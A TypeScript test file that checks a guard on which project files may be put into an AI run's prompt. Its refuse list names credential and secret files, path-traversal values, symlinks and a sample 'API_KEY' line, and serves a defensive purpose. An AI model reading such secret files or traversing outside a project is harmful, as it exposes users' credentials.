    await expect(missionFiles(request, { kind: "free" }, list)).rejects.toMatchObject({
      code: "not_allowed",
    });
  });

  test("refuses hidden, secret, non-document and non-relative names", async () => {
    const refused = [
      ".private/notes.md",
      ".claude/skills/reports/notes.md",
      ".agents/skills/.private/SKILL.md",
      ".env.txt",
      "credentials/notes.md",
      "passwords.txt",
      "key.pem.txt",
      "run.sh",
      "../outside.md",
    ];
    for (const name of refused) await put(name, "Report");
    await put("docs/run.md", "Report");
    for (const name of [
      ...refused,
      join(folder, "docs/run.md"),
      "docs/../docs/run.md",
      "missing.md",
    ])
      await expect(selected(name)).rejects.toBeInstanceOf(RunRefused);
  });

  test("cannot select a personal skill, hidden folder or symlink as the project", async () => {
    await put("../.claude/skills/check/SKILL.md", "Personal");
    await put(".hidden/SKILL.md", "Hidden");
    await put("skills/SKILL.md", "Allowed");
    await symlink("skills", join(folder, "alias"));
    const request = mission("SKILL.md");
    for (const path of ["../.claude/skills/check", ".hidden", "alias"]) {
      const project = { ...request.project, folder: join(folder, path) };
      await expect(missionFiles({ ...request, project }, undefined, list)).rejects.toBeInstanceOf(
        RunRefused,
      );
    }
  });

  test("refuses links even to another allowed file, and directories", async () => {
    await put("docs/report.md", "Report");
    await symlink("docs/report.md", join(folder, "alias.md"));
    await symlink("docs", join(folder, "linked"));
    await mkdir(join(folder, "folder.md"));
    for (const name of ["alias.md", "linked/report.md", "folder.md"])
      await expect(selected(name)).rejects.toBeInstanceOf(RunRefused);
    await link(join(folder, "docs/report.md"), join(folder, "copy.md"));
    for (const name of ["copy.md", "docs/report.md"])
      await expect(selected(name)).rejects.toBeInstanceOf(RunRefused);
  });

  test("refuses the whole selection for secrets, binary data or invalid UTF-8", async () => {
    await put("report.md", "Report");
    for (const text of ["API_KEY=example1234", "a\0b", Buffer.from([0xff]), "  "]) {
      await put("note.txt", text);
      await expect(selected("report.md", "note.txt")).rejects.toBeInstanceOf(RunRefused);
    }
  });

  test("bounds file count, bytes per document and the final prompt length", async () => {
    await put("report.md", "Report");
    await expect(selected(...Array(6).fill("report.md"))).rejects.toBeInstanceOf(RunRefused);
    await put("large.txt", "海".repeat(6000));
    await expect(selected("large.txt")).rejects.toBeInstanceOf(RunRefused);
    await put("first.txt", "word ".repeat(2500));
    await put("second.txt", "word ".repeat(2500));
    expect(await selected("first.txt")).toContain("word ");
    await expect(selected("first.txt", "second.txt")).rejects.toBeInstanceOf(RunRefused);
  });
});
